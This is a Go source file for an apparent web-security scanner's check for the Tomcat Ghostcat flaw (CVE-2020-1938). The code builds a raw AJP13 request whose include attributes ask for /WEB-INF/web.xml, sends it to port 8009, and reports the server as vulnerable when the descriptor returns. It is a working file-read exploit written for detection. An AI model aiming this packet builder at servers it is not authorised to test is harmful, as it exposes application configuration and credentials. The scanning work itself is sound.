package apps

import (
	"bytes"
	"context"
	"encoding/binary"
	"errors"
	"io"
	"net"
	"net/url"
	"strconv"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Ghostcat{}) }

const ruleGhostcat = "app.tomcat.cve-2020-1938"

// ajpPort is AJP's port (a variable for tests).
var ajpPort = 8009

// Ghostcat checks Apache Tomcat's AJP connector for CVE-2020-1938
// (before 7.0.100, 8.5.51, and 9.0.31): AJP trusts the request attributes
// its client sends, so javax.servlet.include.* attributes make the default
// servlet include any file under the web application, WEB-INF included
// (its configuration, classes, and the credentials in them); where the
// application lets files be uploaded, a JSP among them runs.
//
// Where the site shows Java, it connects to AJP (port 8009 on the target's
// host) and sends one request whose attributes include /WEB-INF/web.xml:
// a deployment descriptor in the answer is reported. It reads a file;
// nothing runs. Fixed Tomcat listens for AJP only on localhost, with a
// secret. Validated on Tomcat 9.0.30 and 9.0.97 in test/labs/ghostcat.
type Ghostcat struct{}

func (Ghostcat) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.tomcat.ghostcat",
		Name: "Tomcat AJP file inclusion (Ghostcat, CVE-2020-1938)",
		Description: "On Java sites, connects to Tomcat's AJP port (8009) and asks, through the include attributes AJP " +
			"trusts, for /WEB-INF/web.xml: the deployment descriptor in the answer means anyone reaching AJP reads the " +
			"application's files. Reads one file.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Shows(stack.Language, "java")},
		Affects:       []engine.Affected{{Product: "apache_tomcat", Versions: []string{"<7.0.100", "8.0", "8.5.0 - 8.5.50", "9.0.0 - 9.0.30"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "tomcat", "java", "disclosure"},
		Rules:         []string{ruleGhostcat},
	}
}

// ajpString is an AJP string: its length, the bytes, and a NUL.
func ajpString(b []byte, s string) []byte {
	b = binary.BigEndian.AppendUint16(b, uint16(len(s))) //nolint:gosec // short strings
	b = append(b, s...)
	return append(b, 0)
}

// ajpIncludeRequest is an AJP13 FORWARD_REQUEST (GET) for a path under the
// application, with the include attributes asking the default servlet for
// file.
func ajpIncludeRequest(host string, port int, file string) []byte {
	b := []byte{0x02, 0x02} // FORWARD_REQUEST, GET
	b = ajpString(b, "HTTP/1.1")
	b = ajpString(b, "/yawast-ghostcat.txt")
	b = ajpString(b, "127.0.0.1")
	b = ajpString(b, "localhost")
	b = ajpString(b, host)
	b = binary.BigEndian.AppendUint16(b, uint16(port)) //nolint:gosec // a port
	b = append(b, 0)                                   // is_ssl
	b = binary.BigEndian.AppendUint16(b, 1)            // one header
	b = append(b, 0xA0, 0x0B)                          // Host
	b = ajpString(b, host)
	for _, a := range [][2]string{
		{"javax.servlet.include.request_uri", "/"},
		{"javax.servlet.include.path_info", file},
		{"javax.servlet.include.servlet_path", "/"},
	} {
		b = append(b, 0x0A) // req_attribute
		b = ajpString(b, a[0])
		b = ajpString(b, a[1])
	}
	b = append(b, 0xFF)
	pkt := []byte{0x12, 0x34}
	pkt = binary.BigEndian.AppendUint16(pkt, uint16(len(b))) //nolint:gosec // one packet
	return append(pkt, b...)
}

// ajpResponse reads AJP13 packets to END_RESPONSE, returning the status and
// the body.
func ajpResponse(r io.Reader) (int, []byte, error) {
	status := 0
	var body bytes.Buffer
	for range 256 {
		var hdr [4]byte
		if _, err := io.ReadFull(r, hdr[:]); err != nil {
			return status, body.Bytes(), err
		}
		if hdr[0] != 'A' || hdr[1] != 'B' {
			return status, body.Bytes(), errors.New("not AJP")
		}
		p := make([]byte, binary.BigEndian.Uint16(hdr[2:]))
		if _, err := io.ReadFull(r, p); err != nil || len(p) == 0 {
			return status, body.Bytes(), err
		}
		switch p[0] {
		case 0x04: // SEND_HEADERS: the status first
			if len(p) >= 3 {
				status = int(binary.BigEndian.Uint16(p[1:3]))
			}
		case 0x03: // SEND_BODY_CHUNK: its length, then the bytes
			if len(p) >= 3 {
				n := int(binary.BigEndian.Uint16(p[1:3]))
				body.Write(p[3:min(len(p), 3+n)])
			}
		case 0x05: // END_RESPONSE
			return status, body.Bytes(), nil
		}
		if body.Len() > 1<<20 {
			break
		}
	}
	return status, body.Bytes(), nil
}

func (Ghostcat) Run(ctx context.Context, env *engine.Env) error {
	host := env.Target.Hostname()
	hostPort := net.JoinHostPort(host, strconv.Itoa(ajpPort))
	dctx, cancel := context.WithTimeout(ctx, 10*time.Second)
	defer cancel()
	c, err := env.HTTP.Dial(dctx, &url.URL{Scheme: "tcp", Host: hostPort})
	if err != nil {
		return nil // no AJP here
	}
	defer func() { _ = c.Close() }()
	_ = c.SetDeadline(time.Now().Add(10 * time.Second))
	if _, err := c.Write(ajpIncludeRequest(host, 80, "/WEB-INF/web.xml")); err != nil {
		return nil
	}
	status, body, _ := ajpResponse(c)
	m := webXML.Find(body)
	if status != 200 || m == nil {
		return nil
	}
	excerpt := string(body)
	if len(excerpt) > 600 {
		excerpt = excerpt[:600]
	}
	env.Emit(finding.Finding{RuleID: ruleGhostcat, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: "ajp://" + hostPort + "/WEB-INF/web.xml", Method: "AJP13 FORWARD_REQUEST"},
		Evidence: finding.Evidence{Payload: "javax.servlet.include.path_info=/WEB-INF/web.xml", Highlight: string(m),
			Data: map[string]string{"port": strconv.Itoa(ajpPort), "file": "/WEB-INF/web.xml", "excerpt": excerpt,
				"shown": "AJP answered a request whose include attributes named /WEB-INF/web.xml with the deployment descriptor"}}})
	return nil
}
